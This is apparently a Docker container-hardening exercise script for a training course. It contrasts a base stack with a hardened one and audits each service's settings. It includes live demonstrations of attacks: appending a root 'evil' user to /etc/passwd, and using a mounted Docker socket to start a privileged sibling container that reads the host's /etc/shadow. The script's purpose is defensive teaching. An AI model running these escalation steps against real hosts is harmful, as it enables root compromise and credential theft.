#!/usr/bin/env bash
# Exercise 1 - harden the stack, and prove each control with an attack that must now fail.
set -euo pipefail
export MSYS_NO_PATHCONV=1
HERE="$(cd "$(dirname "$0")" && { pwd -W 2>/dev/null || pwd; })"
EX="$HERE/../../exercises"
STACK="$EX/stack"
[ -f "$STACK/.env" ] || cp "$STACK/.env.example" "$STACK/.env"
base()     { docker compose -f "$STACK/compose.yaml" "$@"; }
hardened() { docker compose -f "$STACK/compose.yaml" -f "$HERE/compose.hardened.yaml" "$@"; }

echo "== A. the base stack =="
base up -d --wait --force-recreate >/dev/null 2>&1
"$EX/01-harden/attack.sh"

echo
echo "== B. the hardened stack =="
hardened up -d --wait --force-recreate >/dev/null 2>&1
hardened ps --format '  {{.Service}}: {{.Status}}'
"$EX/01-harden/attack.sh" "$HERE/compose.hardened.yaml"
echo "  smoke test through the proxy:"
echo "    GET /ready -> $(curl -s -m 5 http://127.0.0.1:18700/ready)"
echo "    POST /jobs -> $(curl -s -m 5 -X POST -H 'content-type: application/json' -d '{"text":"hardened stack works"}' http://127.0.0.1:18700/jobs | cut -c1-60)..."

echo
echo "== C. per-service audit =="
for svc in proxy api worker db redis; do
  id=$(hardened ps -q "$svc")
  docker inspect -f "  $svc: user={{.Config.User}} readonly={{.HostConfig.ReadonlyRootfs}} capdrop={{.HostConfig.CapDrop}} secopt={{.HostConfig.SecurityOpt}}" "$id"
done

echo
echo "== D. no-new-privileges and setuid (sudo-demo) =="
docker build -q -t week07-sudo-demo "$EX/01-harden/sudo-demo" >/dev/null
echo "  default:                  $(docker run --rm week07-sudo-demo sudo id 2>&1 | head -1)"
echo "  --cap-drop ALL:           $(docker run --rm --cap-drop ALL week07-sudo-demo sudo id 2>&1 | head -1)"
echo "  no-new-privileges:        $(docker run --rm --security-opt no-new-privileges:true week07-sudo-demo sudo id 2>&1 | head -1)"
echo "  UID 0 with --cap-drop ALL, writable rootfs:  $(docker run --rm -u 0 --cap-drop ALL week07-jobs:1.0 sh -c 'echo evil:x:0:0::/:/bin/sh >> /etc/passwd && echo /etc/passwd written' 2>&1 | head -1)"
echo "  UID 0 with --cap-drop ALL, --read-only:      $(docker run --rm -u 0 --cap-drop ALL --read-only week07-jobs:1.0 sh -c 'echo evil:x:0:0::/:/bin/sh >> /etc/passwd && echo /etc/passwd written' 2>&1 | head -1)"

echo
echo "== E. the Docker socket is root on the host =="
echo "  a container that can only talk to the socket starts a privileged sibling that reads the host's files:"
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock docker:29-cli \
  docker run --rm -v /:/host alpine:3.22 sh -c 'echo "    host /etc/shadow first line: $(head -1 /host/etc/shadow | cut -d: -f1):<redacted>"; echo "    host kernel: $(uname -r)"'
